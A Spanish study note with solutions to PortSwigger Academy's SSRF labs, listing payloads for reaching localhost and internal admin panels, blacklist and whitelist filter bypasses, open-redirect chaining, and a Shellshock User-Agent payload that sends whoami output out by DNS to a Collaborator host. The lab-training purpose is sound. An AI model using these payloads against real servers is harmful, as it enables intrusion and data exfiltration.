---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/ssrf"
formato: curso
leido: 
aliases:
  - PortSwigger SSRF
tags:
  - dominio/web
---

# @portswigger-ssrf-labs

## De qué va

Academy de PortSwigger, módulo **Server-side request forgery (SSRF)**. Siete labs: contra el propio servidor, contra back-ends internos, ciego fuera de banda, y tres de bypass de filtro (lista negra, redirección abierta, lista blanca). Ejes en [[MOC - SSRF]].

## Progresión del módulo

SSRF a localhost → a otro host interno → ciego (OOB) → bypass de lista negra → bypass vía open redirect → bypass de lista blanca → (expert) Shellshock sobre SSRF ciego.

## Labs

### Basic SSRF against the local server

> [!example]- Solución
> **Aísla:** SSRF a localhost → [[MOC - SSRF]]
> El `stockApi` acepta una URL. Cambiar a `http://localhost/admin` → panel admin; luego `http://localhost/admin/delete?username=carlos`.

^local

### Basic SSRF against another back-end system

> [!example]- Solución
> **Aísla:** SSRF a host interno
> Barrer `http://192.168.0.X:8080/admin` con Intruder sobre el último octeto; en el que responde 200, borrar a carlos.

^backend-interno

### Blind SSRF with out-of-band detection

> [!example]- Solución
> **Aísla:** SSRF ciego → [[SSRF - ciego fuera de banda]]
> La cabecera `Referer` se visita server-side. Ponerla a un dominio de Collaborator → hit confirma SSRF ciego.

^ciego-oob

### SSRF with blacklist-based input filter bypass

> [!example]- Solución
> **Aísla:** bypass de lista negra → [[SSRF - bypass de filtros]]
> Bloquea `127.0.0.1` y `localhost`. Usar representación alterna (`http://127.1`, `http://2130706433`) o doble URL-encoding de caracteres, y mezclar mayúsculas (`localhost` → `localHost`). Llegar a `/admin/delete?username=carlos`.

^bypass-lista-negra

### SSRF with filter bypass via open redirection

> [!example]- Solución
> **Aísla:** encadenar open redirect → [[SSRF - bypass de filtros]] + [[Open redirect]]
> El `stockApi` solo acepta URLs del propio host. Usar un endpoint de ese host con open redirect (`/product/nextProduct?path=http://192.168.0.12:8080/admin`) → el servidor sigue el redirect al interno.

^bypass-open-redirect

### SSRF with whitelist-based input filter bypass

> [!example]- Solución
> **Aísla:** bypass de lista blanca → [[SSRF - bypass de filtros]]
> Solo acepta el dominio oficial. Abusar del parser de URL: credenciales embebidas `@` y fragmento `#`. `http://localhost:80%2523@stock.weliketoshop.net/admin` (el `%2523` = `#` doble-codificado engaña al parser: lo que parece host es `stock…` pero resuelve a `localhost`).

^bypass-lista-blanca

### Blind SSRF with Shellshock exploitation

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** SSRF ciego + Shellshock
> 1. Descubrir el rango interno (como en el lab de back-end).
> 2. En el `User-Agent` poner el payload Shellshock con exfil por Collaborator: `() { :; }; /usr/bin/nslookup $(whoami).BURP-COLLAB`.
> 3. Apuntar el SSRF (Referer) a `http://192.168.0.X:8080` barriendo el octeto; el host CGI vulnerable ejecuta y el nombre de usuario llega por DNS.

^shellshock

## Qué me llevo

- [ ] Validar → [[SSRF - ciego fuera de banda]] · [[SSRF - bypass de filtros]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Destinos internos típicos (metadata cloud 169.254.169.254) → [[SSRF - objetivos internos - matriz de referencia]]

## Notas

El lab de Shellshock queda marcado para verificar en vivo; el resto es de alta confianza.
